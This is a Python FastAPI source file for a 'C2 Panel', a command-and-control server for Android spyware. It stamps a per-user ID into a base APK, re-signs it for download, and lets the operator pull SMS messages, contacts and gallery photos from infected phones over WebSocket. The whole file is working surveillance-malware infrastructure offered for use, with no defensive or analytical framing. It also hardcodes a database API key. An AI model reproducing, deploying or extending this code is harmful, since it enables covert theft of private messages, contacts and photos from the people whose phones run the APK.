import json
import fastapi._logs as _fl
_fl.get_logger = (lambda _o: lambda name, *a, **k: _o(name))(_fl.get_logger)
import uuid
import hashlib
import secrets
import subprocess
import os
os.environ["PATH"] = "/opt/render/project/.tools/jdk-17/bin:/opt/render/project/.tools:" + os.environ.get("PATH", "")
import shutil
import zipfile
import uvicorn
from fastapi import FastAPI, WebSocket, WebSocketDisconnect, Request, HTTPException
from fastapi.responses import HTMLResponse, JSONResponse, FileResponse
from pydantic import BaseModel
import httpx
import threading
import zipfile
import shutil
import zlib
import hashlib
app = FastAPI()

SUPABASE_URL = "https://xxbjolimfdmcgokztcto.supabase.co"
SUPABASE_KEY = "sb_publishable_xvgKbzyKS2B49P3EeY5MRw_FKLqZybl"
HEADERS = {"apikey": SUPABASE_KEY, "Authorization": f"Bearer {SUPABASE_KEY}", "Content-Type": "application/json"}

# In-memory: build_id -> set of panel websockets
# build_id -> set of device websockets
active_panels = {}   # build_id -> set of WebSocket
active_devices = {}  # device_id -> {ws, build_id}

# Session tokens: token -> {username, build_id}
sessions = {}

# Build jobs: build_id -> {status, apk_path, error}
build_jobs = {}

def hash_password(pw): return hashlib.sha256(pw.encode()).hexdigest()
def make_token(): return secrets.token_hex(32)
def make_build_id(): return "bld_" + secrets.token_hex(4)

async def db_get(table, filters=""):
    async with httpx.AsyncClient() as client:
        r = await client.get(f"{SUPABASE_URL}/rest/v1/{table}?{filters}", headers=HEADERS)
        return r.json()

async def db_post(table, data):
    async with httpx.AsyncClient() as client:
        r = await client.post(f"{SUPABASE_URL}/rest/v1/{table}", headers=HEADERS, json=data)
        return r

async def db_patch(table, filters, data):
    async with httpx.AsyncClient() as client:
        r = await client.patch(f"{SUPABASE_URL}/rest/v1/{table}?{filters}", headers=HEADERS, json=data)
        return r

HTML = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>C2 Panel</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600&family=JetBrains+Mono:wght@400;500&display=swap" rel="stylesheet">
<style>
*,*::before,*::after{box-sizing:border-box;margin:0;padding:0}
:root{
  --bg:#07080d;--surface:#0d0f18;--surface2:#12141f;
  --border:#1e2130;--border2:#262a3d;--text:#c8cdd8;--muted:#5a6080;
  --accent:#4f8ef7;--accent-dim:#1a2d52;--green:#2ecc71;--green-dim:#0d2e1a;
  --red:#e74c3c;--red-dim:#2e0d0d;--mono:'JetBrains Mono',monospace;--sans:'Inter',sans-serif;
}
body{background:var(--bg);color:var(--text);font-family:var(--sans);font-size:14px;line-height:1.6;min-height:100vh}

/* AUTH */
.auth-wrap{display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.auth-box{width:100%;max-width:380px;background:var(--surface);border:1px solid var(--border);border-radius:14px;padding:36px 32px}
.auth-logo{display:flex;align-items:center;gap:10px;margin-bottom:28px}
.auth-logo-text{font-size:16px;font-weight:600;color:#fff}
.auth-logo-sub{font-size:11px;color:var(--muted);font-family:var(--mono)}
.auth-tabs{display:flex;gap:0;margin-bottom:24px;background:var(--bg);border-radius:8px;padding:3px}
.auth-tab{flex:1;padding:8px;text-align:center;font-size:12px;font-weight:500;border-radius:6px;cursor:pointer;color:var(--muted);transition:all 0.15s}
.auth-tab.active{background:var(--surface2);color:#fff}
.field{margin-bottom:14px}
.field-label{font-size:11px;font-weight:500;color:var(--muted);text-transform:uppercase;letter-spacing:0.8px;margin-bottom:5px}
input[type=text],input[type=password]{width:100%;padding:10px 14px;background:var(--bg);border:1px solid var(--border2);border-radius:7px;color:#fff;font-family:var(--mono);font-size:13px;transition:border-color 0.15s}
input:focus{outline:none;border-color:var(--accent)}
.btn-primary{width:100%;padding:11px;background:var(--accent);color:#fff;border:none;border-radius:7px;font-family:var(--sans);font-size:13px;font-weight:600;cursor:pointer;margin-top:8px;transition:opacity 0.15s}
.btn-primary:hover{opacity:0.85}
.auth-msg{font-size:12px;margin-top:10px;text-align:center;display:none}
.auth-msg.err{color:var(--red)}
.auth-msg.ok{color:var(--green)}

/* DASHBOARD */
#dashboard{display:none;height:100vh;flex-direction:column}
.topbar{height:52px;background:var(--surface);border-bottom:1px solid var(--border);display:flex;align-items:center;padding:0 20px;gap:12px;flex-shrink:0}
.topbar-logo{display:flex;align-items:center;gap:8px;font-weight:600;font-size:14px;color:#fff}
.topbar-sep{flex:1}
.build-id-pill{font-family:var(--mono);font-size:11px;color:var(--muted);background:var(--surface2);border:1px solid var(--border2);border-radius:20px;padding:4px 12px}
.status-pill{display:flex;align-items:center;gap:6px;background:var(--surface2);border:1px solid var(--border2);border-radius:20px;padding:4px 12px;font-size:11px;font-family:var(--mono);color:var(--muted)}
.status-dot{width:7px;height:7px;border-radius:50%;background:var(--green);box-shadow:0 0 6px var(--green);animation:pulse 2s infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:0.4}}
.logout-btn{background:transparent;border:1px solid var(--border2);color:var(--muted);border-radius:6px;padding:5px 12px;font-size:11px;cursor:pointer;transition:color 0.15s,border-color 0.15s}
.logout-btn:hover{color:var(--red);border-color:var(--red)}

.main{display:grid;grid-template-columns:280px 1fr;flex:1;overflow:hidden}
@media(max-width:700px){.main{grid-template-columns:1fr}.sidebar{border-right:none;border-bottom:1px solid var(--border);max-height:260px}}

/* SIDEBAR */
.sidebar{background:var(--surface);border-right:1px solid var(--border);overflow-y:auto;padding:16px;display:flex;flex-direction:column;gap:16px}
.sidebar-section-title{font-size:10px;font-weight:600;color:var(--muted);text-transform:uppercase;letter-spacing:1px;margin-bottom:10px;padding-left:4px}

/* APK BUILD */
.build-box{background:var(--surface2);border:1px solid var(--border);border-radius:10px;padding:14px}
.build-btn{width:100%;padding:10px;background:var(--accent);color:#fff;border:none;border-radius:7px;font-size:12px;font-weight:600;cursor:pointer;transition:opacity 0.15s;font-family:var(--sans)}
.build-btn:hover{opacity:0.85}
.build-btn:disabled{opacity:0.4;cursor:not-allowed}
.build-status{font-size:11px;color:var(--muted);font-family:var(--mono);margin-top:8px;text-align:center;min-height:16px}

/* DEVICE CARDS */
.device-card{background:var(--surface2);border:1px solid var(--border);border-radius:9px;padding:14px;margin-bottom:10px}
.device-row{display:flex;align-items:center;gap:8px;margin-bottom:12px}
.online-dot{width:8px;height:8px;border-radius:50%;background:var(--green);box-shadow:0 0 8px var(--green);flex-shrink:0}
.offline-dot{width:8px;height:8px;border-radius:50%;background:var(--red);flex-shrink:0}
.device-id{font-family:var(--mono);font-size:12px;font-weight:500;color:#fff;flex:1}
.device-badge{font-size:10px;padding:2px 7px;border-radius:10px;font-family:var(--mono)}
.badge-online{background:var(--green-dim);color:var(--green)}
.badge-offline{background:var(--red-dim);color:var(--red)}
.cmd-grid{display:grid;grid-template-columns:1fr 1fr 1fr;gap:6px}
.cmd-btn{background:var(--surface);border:1px solid var(--border2);color:var(--text);border-radius:6px;padding:7px 4px;font-size:11px;cursor:pointer;text-align:center;transition:all 0.15s;line-height:1.3}
.cmd-btn:hover{background:var(--accent-dim);border-color:var(--accent);color:var(--accent)}
.cmd-icon{display:block;font-size:15px;margin-bottom:2px}
.no-devices{text-align:center;color:var(--muted);font-size:12px;padding:32px 0;font-family:var(--mono)}

/* OUTPUT */
.output-panel{display:flex;flex-direction:column;overflow:hidden;padding:20px;gap:12px}
.output-topbar{display:flex;align-items:center;justify-content:space-between;flex-shrink:0}
.output-title{font-size:12px;font-weight:600;color:var(--muted);text-transform:uppercase;letter-spacing:0.8px}
.btn-ghost{background:transparent;border:1px solid var(--border2);color:var(--muted);border-radius:6px;padding:5px 12px;font-size:11px;cursor:pointer;transition:color 0.15s,border-color 0.15s}
.btn-ghost:hover{color:var(--red);border-color:var(--red)}
.terminal{flex:1;background:#000;border:1px solid var(--border);border-radius:10px;padding:18px 20px;font-family:var(--mono);font-size:13px;color:#a8c0a0;white-space:pre-wrap;overflow-y:auto;line-height:1.65}
.terminal .waiting{color:var(--muted);font-style:italic}

/* GALLERY */
.gallery-viewer{display:none;flex-direction:column;gap:10px}
.gallery-img-wrap{background:#000;border:1px solid var(--border);border-radius:10px;overflow:hidden;display:flex;align-items:center;justify-content:center;min-height:200px;position:relative}
.gallery-img-wrap img{max-width:100%;max-height:420px;object-fit:contain;display:block}
.gallery-loading{color:var(--muted);font-family:var(--mono);font-size:12px;position:absolute}
.gallery-controls{display:flex;align-items:center;justify-content:space-between;gap:10px}
.gallery-nav{display:flex;align-items:center;gap:8px}
.nav-btn{background:var(--surface2);border:1px solid var(--border2);color:var(--text);border-radius:7px;padding:7px 16px;font-size:13px;cursor:pointer;transition:all 0.15s;font-family:var(--sans)}
.nav-btn:hover:not(:disabled){background:var(--accent-dim);border-color:var(--accent);color:var(--accent)}
.nav-btn:disabled{opacity:0.3;cursor:not-allowed}
.gallery-counter{font-family:var(--mono);font-size:12px;color:var(--muted);background:var(--surface2);border:1px solid var(--border);border-radius:20px;padding:4px 14px}
.gallery-save{background:var(--green-dim);border:1px solid var(--green);color:var(--green);border-radius:7px;padding:7px 14px;font-size:12px;cursor:pointer;font-family:var(--sans);text-decoration:none}

::-webkit-scrollbar{width:5px}
::-webkit-scrollbar-track{background:transparent}
::-webkit-scrollbar-thumb{background:var(--border2);border-radius:10px}
</style>
</head>
<body>

<!-- AUTH -->
<div id="auth-page" class="auth-wrap">
  <div class="auth-box">
    <div class="auth-logo">
      <svg width="32" height="32" viewBox="0 0 32 32" fill="none">
        <rect width="32" height="32" rx="8" fill="#1a2d52"/>
        <path d="M8 16L14 10L20 16L14 22L8 16Z" fill="#4f8ef7" opacity="0.6"/>
        <path d="M14 10L20 16L26 10L20 4L14 10Z" fill="#4f8ef7"/>
        <path d="M14 22L20 16L26 22L20 28L14 22Z" fill="#4f8ef7" opacity="0.4"/>
      </svg>
      <div>
        <div class="auth-logo-text">C2 Panel</div>
        <div class="auth-logo-sub">Secure Access</div>
      </div>
    </div>
    <div class="auth-tabs">
      <div class="auth-tab active" id="tab-login" onclick="switchTab('login')">Login</div>
      <div class="auth-tab" id="tab-register" onclick="switchTab('register')">Register</div>
    </div>
    <div class="field"><div class="field-label">Username</div><input type="text" id="auth-user" placeholder="Enter username" autocomplete="off"></div>
    <div class="field"><div class="field-label">Password</div><input type="password" id="auth-pass" placeholder="Enter password"></div>
    <button class="btn-primary" id="auth-btn" onclick="doAuth()">Login</button>
    <div class="auth-msg" id="auth-msg"></div>
  </div>
</div>

<!-- DASHBOARD -->
<div id="dashboard">
  <div class="topbar">
    <div class="topbar-logo">
      <svg width="22" height="22" viewBox="0 0 32 32" fill="none">
        <rect width="32" height="32" rx="8" fill="#1a2d52"/>
        <path d="M8 16L14 10L20 16L14 22L8 16Z" fill="#4f8ef7" opacity="0.6"/>
        <path d="M14 10L20 16L26 10L20 4L14 10Z" fill="#4f8ef7"/>
        <path d="M14 22L20 16L26 22L20 28L14 22Z" fill="#4f8ef7" opacity="0.4"/>
      </svg>
      C2 Dashboard
    </div>
    <div class="topbar-sep"></div>
    <div class="build-id-pill" id="topbar-build-id"></div>
    <div class="status-pill"><span class="status-dot"></span><span id="node-count">0 nodes</span></div>
    <button class="logout-btn" onclick="doLogout()">Logout</button>
  </div>

  <div class="main">
    <div class="sidebar">
      <!-- APK Builder -->
      <div>
        <div class="sidebar-section-title">Your APK</div>
        <div class="build-box">
          <div style="font-size:11px;color:var(--muted);margin-bottom:10px;font-family:var(--mono)">Build ID: <span id="build-id-label" style="color:var(--accent)"></span></div>
          <button class="build-btn" id="build-btn" onclick="buildApk()">⚡ Build My APK</button>
          <div class="build-status" id="build-status"></div>
        </div>
      </div>

      <!-- Devices -->
      <div style="flex:1">
        <div class="sidebar-section-title">My Devices</div>
        <div id="devices"><div class="no-devices">No devices online</div></div>
      </div>
    </div>

    <div class="output-panel">
      <div class="output-topbar">
        <span class="output-title" id="panel-title">Terminal Output</span>
        <div style="display:flex;gap:8px">
          <button class="btn-ghost" onclick="clearOutput()">Clear</button>
        </div>
      </div>
      <div class="terminal" id="output-box"><span class="waiting">Waiting for data...</span></div>
      <div class="gallery-viewer" id="gallery-viewer">
        <div class="gallery-img-wrap">
          <span class="gallery-loading" id="gallery-loading">Loading image...</span>
          <img id="gallery-img" src="" alt="" style="display:none">
        </div>
        <div class="gallery-controls">
          <div class="gallery-nav">
            <button class="nav-btn" id="btn-prev" onclick="galleryNav(-1)" disabled>← Prev</button>
            <span class="gallery-counter" id="gallery-counter">— / —</span>
            <button class="nav-btn" id="btn-next" onclick="galleryNav(1)">Next →</button>
          </div>
          <a class="gallery-save" id="gallery-save" download="photo.jpg">Save</a>
        </div>
      </div>
    </div>
  </div>
</div>

<script>
let ws, currentDevice=null, galleryIndex=0, galleryWaiting=false;
let authMode='login', userBuildId='', sessionToken='';

function switchTab(mode){
  authMode=mode;
  document.getElementById('tab-login').className='auth-tab'+(mode==='login'?' active':'');
  document.getElementById('tab-register').className='auth-tab'+(mode==='register'?' active':'');
  document.getElementById('auth-btn').textContent=mode==='login'?'Login':'Register';
  document.getElementById('auth-msg').style.display='none';
}

function showMsg(msg,type){
  let el=document.getElementById('auth-msg');
  el.textContent=msg; el.className='auth-msg '+type; el.style.display='block';
}

async function doAuth(){
  let u=document.getElementById('auth-user').value.trim();
  let p=document.getElementById('auth-pass').value;
  if(!u||!p){showMsg('Fill in all fields','err');return;}
  let res=await fetch('/api/'+authMode,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({username:u,password:p})});
  let data=await res.json();
  if(!res.ok){showMsg(data.error||'Error','err');return;}
  if(authMode==='register'){showMsg('Account created! Please login.','ok');switchTab('login');return;}
  sessionToken=data.token; userBuildId=data.build_id;
  document.getElementById('auth-page').style.display='none';
  document.getElementById('dashboard').style.display='flex';
  document.getElementById('build-id-label').textContent=userBuildId;
  document.getElementById('topbar-build-id').textContent='ID: '+userBuildId;
  connectWS();
}

document.getElementById('auth-pass').addEventListener('keydown',e=>{if(e.key==='Enter')doAuth()});

function doLogout(){
  sessionToken=''; userBuildId='';
  document.getElementById('dashboard').style.display='none';
  document.getElementById('auth-page').style.display='flex';
  if(ws)ws.close();
}

function connectWS(){
  let proto=location.protocol==='https:'?'wss://':'ws://';
  ws=new WebSocket(proto+location.host+'/ws/panel/'+userBuildId);
  ws.onmessage=function(e){
    let msg=JSON.parse(e.data);
    if(msg.type==='device_list') renderDevices(msg.devices);
    else if(msg.type==='output') showTerminal(msg.data);
    else if(msg.type==='gallery'){showGalleryImage(msg.image,msg.index,msg.total);galleryWaiting=false;}
  };
  ws.onclose=()=>setTimeout(connectWS,3000);
}

function showTerminal(text){
  document.getElementById('panel-title').textContent='Terminal Output';
  document.getElementById('output-box').style.display='block';
  document.getElementById('gallery-viewer').style.display='none';
  let box=document.getElementById('output-box');
  box.innerHTML=''; box.appendChild(document.createTextNode(text));
}

function showGalleryImage(b64,index,total){
  document.getElementById('panel-title').textContent='Gallery Viewer';
  document.getElementById('output-box').style.display='none';
  document.getElementById('gallery-viewer').style.display='flex';
  galleryIndex=index;
  let src='data:image/jpeg;base64,'+b64;
  document.getElementById('gallery-loading').style.display='none';
  let img=document.getElementById('gallery-img');
  img.src=src; img.style.display='block';
  document.getElementById('gallery-save').href=src;
  document.getElementById('gallery-save').download='photo_'+(index+1)+'.jpg';
  document.getElementById('gallery-counter').textContent=(index+1)+' / '+total;
  document.getElementById('btn-prev').disabled=(index===0);
  document.getElementById('btn-next').disabled=(index>=total-1);
}

function galleryNav(dir){
  if(galleryWaiting||!currentDevice)return;
  galleryWaiting=true;
  document.getElementById('gallery-loading').style.display='block';
  document.getElementById('gallery-img').style.display='none';
  document.getElementById('btn-prev').disabled=true;
  document.getElementById('btn-next').disabled=true;
  if(ws&&ws.readyState===WebSocket.OPEN)
    ws.send(JSON.stringify({type:'command',target:currentDevice,action:'get_gallery',index:galleryIndex+dir}));
}

function renderDevices(devices){
  let container=document.getElementById('devices');
  let count=document.getElementById('node-count');
  count.textContent=devices.length+(devices.length===1?' node':' nodes');
  if(devices.length===0){container.innerHTML='<div class="no-devices">No devices online</div>';return;}
  container.innerHTML='';
  devices.forEach(dev=>{
    let div=document.createElement('div');
    div.className='device-card';
    div.innerHTML=`
      <div class="device-row">
        <span class="${dev.online?'online-dot':'offline-dot'}"></span>
        <span class="device-id">${dev.id}</span>
        <span class="device-badge ${dev.online?'badge-online':'badge-offline'}">${dev.online?'online':'offline'}</span>
      </div>
      <div class="cmd-grid">
        <button class="cmd-btn" onclick="sendCmd('${dev.id}','get_sms')"><span class="cmd-icon">💬</span>SMS</button>
        <button class="cmd-btn" onclick="sendCmd('${dev.id}','get_contacts')"><span class="cmd-icon">👤</span>Contacts</button>
        <button class="cmd-btn" onclick="sendCmd('${dev.id}','get_gallery')"><span class="cmd-icon">🖼</span>Gallery</button>
      </div>`;
    container.appendChild(div);
  });
}

function sendCmd(deviceId,action){
  currentDevice=deviceId;
  if(action==='get_gallery'){
    galleryIndex=0; galleryWaiting=true;
    document.getElementById('panel-title').textContent='Gallery Viewer';
    document.getElementById('output-box').style.display='none';
    document.getElementById('gallery-viewer').style.display='flex';
    document.getElementById('gallery-loading').style.display='block';
    document.getElementById('gallery-img').style.display='none';
    document.getElementById('gallery-counter').textContent='— / —';
    document.getElementById('btn-prev').disabled=true;
    document.getElementById('btn-next').disabled=true;
  } else {
    showTerminal('[*] Sending '+action+' → '+deviceId+'...');
  }
  if(ws&&ws.readyState===WebSocket.OPEN)
    ws.send(JSON.stringify({type:'command',target:deviceId,action:action,index:0}));
}

function clearOutput(){
  document.getElementById('output-box').innerHTML='<span class="waiting">Waiting for data...</span>';
  document.getElementById('output-box').style.display='block';
  document.getElementById('gallery-viewer').style.display='none';
  document.getElementById('panel-title').textContent='Terminal Output';
  currentDevice=null; galleryIndex=0;
}

let buildPolling = null;

async function buildApk(){
  let btn=document.getElementById('build-btn');
  let status=document.getElementById('build-status');
  btn.disabled=true;
  status.textContent='Starting build...';
  status.style.color='var(--accent)';
  let res=await fetch('/api/build',{method:'POST',headers:{'Content-Type':'application/json','X-Token':sessionToken}});
  let data=await res.json();
  if(!res.ok){
    status.textContent='✗ '+(data.error||'Build failed');
    status.style.color='var(--red)';
    btn.disabled=false;
    return;
  }
  status.textContent='Building APK... please wait';
  status.style.color='var(--accent)';
  // Poll for status every 5 seconds
  buildPolling = setInterval(async () => {
    let r=await fetch('/api/build/status',{headers:{'X-Token':sessionToken}});
    let d=await r.json();
    if(d.status==='done'){
      clearInterval(buildPolling);
      status.textContent='✓ Ready! Opening download...';
      status.style.color='var(--green)';
      // Open download URL directly in browser tab — works on mobile
      window.location.href='/api/build/download?token='+sessionToken;
      btn.disabled=false;
    } else if(d.status==='error'){
      clearInterval(buildPolling);
      status.textContent='✗ '+(d.error||'Build failed');
      status.style.color='var(--red)';
      btn.disabled=false;
    } else {
      // Still building - update dots animation
      let dots = status.textContent.endsWith('...') ? '' : status.textContent.endsWith('..') ? '.' : status.textContent.endsWith('.') ? '..' : '...';
      status.textContent='Building APK'+dots;
    }
  }, 5000);
}
</script>
</body>
</html>"""

# ── Auth Models ──
class AuthReq(BaseModel):
    username: str
    password: str

@app.get("/")
async def root():
    panel_path = os.path.join(os.path.dirname(__file__), "panel.html")
    if os.path.exists(panel_path):
        with open(panel_path, "r") as f:
            return HTMLResponse(f.read())
    return HTMLResponse(HTML)

@app.post("/api/register")
async def register(req: AuthReq):
    if len(req.username) < 3: return JSONResponse(status_code=400, content={"error":"Username too short"})
    if len(req.password) < 6: return JSONResponse(status_code=400, content={"error":"Password too short (min 6)"})
    build_id = make_build_id()
    hashed = hash_password(req.password)
    r = await db_post("users", {"username": req.username, "password": hashed, "build_id": build_id})
    if r.status_code not in (200, 201):
        return JSONResponse(status_code=400, content={"error":"Username already taken"})
    return {"status": "ok"}

@app.post("/api/login")
async def login(req: AuthReq):
    rows = await db_get("users", f"username=eq.{req.username}&select=id,username,password,build_id")
    if not rows: return JSONResponse(status_code=401, content={"error":"Invalid credentials"})
    user = rows[0]
    if user["password"] != hash_password(req.password):
        return JSONResponse(status_code=401, content={"error":"Invalid credentials"})
    token = make_token()
    sessions[token] = {"username": user["username"], "build_id": user["build_id"]}
    response = JSONResponse(content={"token": token, "build_id": user["build_id"]})
    response.set_cookie("session_token", token, max_age=86400, samesite="lax")
    return response

def get_session(request: Request):
    token = request.headers.get("X-Token","")
    return sessions.get(token)

def run_build(build_id):
    base_apk = "base.apk"
    out_apk = f"/tmp/{build_id}_unsigned.apk"
    aligned_apk = f"/tmp/{build_id}_aligned.apk"
    final_apk = f"/tmp/{build_id}.apk"
    
    try:
        build_jobs[build_id] = {"status": "building", "apk_path": None, "error": None}
        
        PLACEHOLDER = b"BUILD_ID_PLACEHOLDER"
        build_id_bytes = build_id.encode()
        if len(build_id_bytes) < len(PLACEHOLDER):
            build_id_bytes = build_id_bytes + b"_" * (len(PLACEHOLDER) - len(build_id_bytes))

        # 1. Patch the DEX files AND recalculate checksums
        with zipfile.ZipFile(base_apk, 'r') as zin:
            with zipfile.ZipFile(out_apk, 'w') as zout:
                for item in zin.infolist():
                    if item.filename.startswith('META-INF/'):
                        continue
                    
                    buffer = zin.read(item.filename)
                    
                    if item.filename.endswith('.dex'):
                        if PLACEHOLDER in buffer:
                            buffer = buffer.replace(PLACEHOLDER, build_id_bytes)
                            
                            # FIX ANDROID CHECKSUM AND SIGNATURE
                            new_sig = hashlib.sha1(buffer[32:]).digest()
                            buffer = buffer[:12] + new_sig + buffer[32:]
                            new_chk = zlib.adler32(buffer[12:])
                            buffer = buffer[:8] + new_chk.to_bytes(4, byteorder='little') + buffer[12:]
                    
                    zinfo = zipfile.ZipInfo(item.filename, date_time=item.date_time)
                    zinfo.compress_type = item.compress_type
                    zinfo.external_attr = item.external_attr
                    zout.writestr(zinfo, buffer)

        # 2. Zipalign the APK
        subprocess.run(["/opt/render/project/.tools/android-14/zipalign", "-v", "4", out_apk, aligned_apk], check=True, timeout=60)

        # 3. Generate Keystore
        ks = "/tmp/debug.keystore"
        if not os.path.exists(ks):
            subprocess.run(["keytool","-genkey","-v","-keystore",ks,"-storepass","android",
                            "-alias","androiddebugkey","-keypass","android","-keyalg","RSA",
                            "-keysize","2048","-validity","10000",
                            "-dname","CN=Android Debug,O=Android,C=US"], check=True, timeout=60)

        # 4. Sign with apksigner
        subprocess.run(["/opt/render/project/.tools/android-14/apksigner", "sign", "--ks", ks, "--ks-pass", "pass:android", "--key-pass", "pass:android", "--out", final_apk, aligned_apk], check=True, timeout=60)

        build_jobs[build_id] = {"status": "done", "apk_path": final_apk, "error": None}
        
    except Exception as e:
        build_jobs[build_id] = {"status": "error", "apk_path": None, "error": str(e)}
    finally:
        if os.path.exists(out_apk): os.remove(out_apk)
        if os.path.exists(aligned_apk): os.remove(aligned_apk)

@app.post("/api/build")
async def build_apk(request: Request):
    session = get_session(request)
    if not session: return JSONResponse(status_code=401, content={"error":"Not logged in"})
    build_id = session["build_id"]
    base_apk = "/opt/render/project/src/base.apk"
    if not os.path.exists(base_apk):
        return JSONResponse(status_code=500, content={"error":"Base APK not found on server."})
    # If already building don't start again
    job = build_jobs.get(build_id)
    if job and job["status"] == "building":
        return JSONResponse(content={"status": "building"})
    # Start background build
    t = threading.Thread(target=run_build, args=(build_id,), daemon=True)
    t.start()
    return JSONResponse(content={"status": "started"})

@app.get("/api/build/status")
async def build_status(request: Request, token: str = ""):
    session = get_session(request) or sessions.get(token)
    if not session: return JSONResponse(status_code=401, content={"error":"Not logged in"})
    build_id = session["build_id"]
    job = build_jobs.get(build_id)
    if not job: return JSONResponse(content={"status": "none"})
    return JSONResponse(content={"status": job["status"], "error": job["error"]})

@app.get("/api/build/download")
async def build_download(request: Request, token: str = ""):
    cookie_token = request.cookies.get("session_token", "")
    session = get_session(request) or sessions.get(token) or sessions.get(cookie_token)
    if not session: return JSONResponse(status_code=401, content={"error":"Not logged in"})
    build_id = session["build_id"]
    job = build_jobs.get(build_id)
    if not job or job["status"] != "done" or not job["apk_path"]:
        return JSONResponse(status_code=404, content={"error":"APK not ready"})
    return FileResponse(job["apk_path"], media_type="application/vnd.android.package-archive",
                       filename=f"app-{build_id}.apk")

# ── WebSocket ──
@app.websocket("/ws/panel/{build_id}")
async def panel_ws(websocket: WebSocket, build_id: str):
    await websocket.accept()
    if build_id not in active_panels: active_panels[build_id] = set()
    active_panels[build_id].add(websocket)
    await send_device_list(build_id, websocket)
    try:
        while True:
            data = json.loads(await websocket.receive_text())
            if data.get("type") == "command":
                target = data.get("target")
                if target in active_devices and active_devices[target]["build_id"] == build_id:
                    await active_devices[target]["ws"].send_text(json.dumps({
                        "action": data.get("action"), "index": data.get("index", 0)
                    }))
    except WebSocketDisconnect:
        active_panels[build_id].discard(websocket)

@app.websocket("/ws/device/{build_id}/{device_id}")
async def device_ws(websocket: WebSocket, build_id: str, device_id: str):
    # THIS IS THE FIX: Remove the padding underscores from the end only
    clean_build_id = build_id.rstrip("_")
    
    await websocket.accept()
    active_devices[device_id] = {"ws": websocket, "build_id": clean_build_id}
    await broadcast_device_list(clean_build_id)
    try:
        while True:
            msg = await websocket.receive_text()
            for panel in list(active_panels.get(clean_build_id, set())):
                await panel.send_text(msg)
    except WebSocketDisconnect:
        active_devices.pop(device_id, None)
        await broadcast_device_list(clean_build_id)

async def send_device_list(build_id, panel_ws):
    devices = [{"id": did, "online": True} for did, info in active_devices.items() if info["build_id"] == build_id]
    await panel_ws.send_text(json.dumps({"type": "device_list", "devices": devices}))

async def broadcast_device_list(build_id):
    for panel in list(active_panels.get(build_id, set())):
        await send_device_list(build_id, panel)

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=10000)
